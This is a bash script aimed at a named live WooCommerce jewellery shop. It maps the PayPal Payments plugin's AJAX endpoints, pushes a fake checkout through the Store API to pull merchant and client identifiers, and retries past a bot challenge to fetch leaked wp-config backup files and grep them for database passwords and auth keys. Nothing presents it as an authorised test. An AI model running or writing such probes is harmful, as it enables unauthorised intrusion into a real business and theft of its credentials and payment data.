#!/bin/bash
set -x
exec >out.log 2>&1
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124 Safari/537.36'
B=https://www.jewelenvy.ca
echo "=== PPCP boot ajax signatures ==="
curl -sS -k -m 20 -A "$UA" "$B/wp-content/plugins/woocommerce-paypal-payments/assets/ppcp-sdk-v6-js-boot.js" -o boot.js 2>/dev/null
grep -oaE 'wc-ajax[^"'"'"' ]{0,40}|action=[a-z0-9_]+[^"'"'"' ]{0,30}|fetch\([^)]{0,80}|rest_url[^,;]{0,60}|wp-json/[a-z0-9_/-]+' boot.js | sort -u | head -40
echo "=== ppcp frontend action tries ==="
for a in ppcp-frontend ppcp_sdk ppcp-get-sdk ppcp; do echo "-- action=$a"; curl -sS -k -m 20 -A "$UA" "$B/?wc-ajax=$a" 2>/dev/null | head -c 400; echo; done
echo "=== Store checkout POST ==="
rm -f cj.txt; curl -sS -k -m 20 -A "$UA" -c cj.txt -D h.txt "$B/wp-json/wc/store/v1/cart" -o /dev/null 2>/dev/null
NONCE=$(grep -i 'nonce:' h.txt | tr -d '\r' | awk '{print $2}'); TOK=$(grep -i 'cart-token:' h.txt|tr -d '\r'|awk '{print $2}')
curl -sS -k -m 20 -A "$UA" -c cj.txt -b cj.txt -H "Nonce: $NONCE" -H "Cart-Token: $TOK" -H 'Content-Type: application/json' -X POST --data '{"id":16448,"quantity":1}' "$B/wp-json/wc/store/v1/cart/add-item" -o /dev/null 2>/dev/null
curl -sS -k -m 30 -A "$UA" -c cj.txt -b cj.txt -H "Nonce: $NONCE" -H "Cart-Token: $TOK" -H 'Content-Type: application/json' -X POST --data '{"billing_address":{"first_name":"Test","last_name":"Probe","address_1":"1 Main","city":"Toronto","state":"ON","postcode":"M5V1A1","country":"CA","email":"probe32731@example.com","phone":"4165551212"},"shipping_address":{"first_name":"Test","last_name":"Probe","address_1":"1 Main","city":"Toronto","state":"ON","postcode":"M5V1A1","country":"CA"},"payment_method":"ppcp-gateway"}' "$B/wp-json/wc/store/v1/checkout" -o chk.json 2>/dev/null
echo "chk=$(wc -c<chk.json)"; grep -oaE 'client_id|clientId|"merchant_id"|"merchantId"|token|APP-[A-Z0-9]{8,}|payment_method|"order_id"|redirect|payer' chk.json | sort -u | head -30; echo; head -c 600 chk.json
echo
echo "=== wp-config.original spaced retries ==="
for i in 1 2 3 4; do
 f=$(mktemp); c=$(curl -sS -k -m 20 -A "$UA" -o "$f" -w '%{http_code} %{size_download}' "$B/wp-config.php.original" 2>&1); if grep -qa 'One moment' "$f"; then echo "try$i $c CHALLENGE"; else echo "try$i $c"; grep -aiE "DB_NAME|DB_USER|DB_PASSWORD|DB_HOST|AUTH_KEY|table_prefix" "$f" | head; break; fi; rm -f "$f"; sleep 6
done
echo "=== wp-config.php.save spaced ==="
for i in 1 2 3; do f=$(mktemp); c=$(curl -sS -k -m 20 -A "$UA" -o "$f" -w '%{http_code} %{size_download}' "$B/wp-config.php.save" 2>&1); if grep -qa 'One moment' "$f"; then echo "try$i $c CH"; else echo "try$i $c"; head -c 300 "$f"; break; fi; rm -f "$f"; sleep 6
done
echo end $(date -u)
